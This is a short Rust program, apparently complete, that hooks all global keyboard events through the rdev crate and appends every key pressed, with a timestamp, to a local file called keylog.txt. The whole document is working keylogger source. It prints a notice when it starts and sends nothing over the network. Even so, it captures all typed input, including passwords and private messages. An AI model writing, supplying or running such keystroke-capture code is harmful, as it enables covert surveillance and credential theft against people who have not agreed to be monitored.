use rdev::{listen, Event};
use std::fs::OpenOptions;
use std::io::Write;
use chrono::Local;

fn callback(event: Event) {
    if let Some(key) = event.name {
        let now = Local::now();
        let log_line = format!("[{}] Key pressed: {}\n", now.format("%Y-%m-%d %H:%M:%S"), key);
        let mut file = OpenOptions::new()
            .create(true)
            .append(true)
            .open("keylog.txt")
            .expect("Failed to open the log file");
            
        if let Err(e) = file.write_all(log_line.as_bytes()) {
            eprintln!("Failed to write into file: {}", e);
        }
    }
}

fn main() {
    println!("Logging keys into keylog.txt");

    if let Err(error) = listen(callback) {
        eprintln!("Error: {:?}", error);
    }
}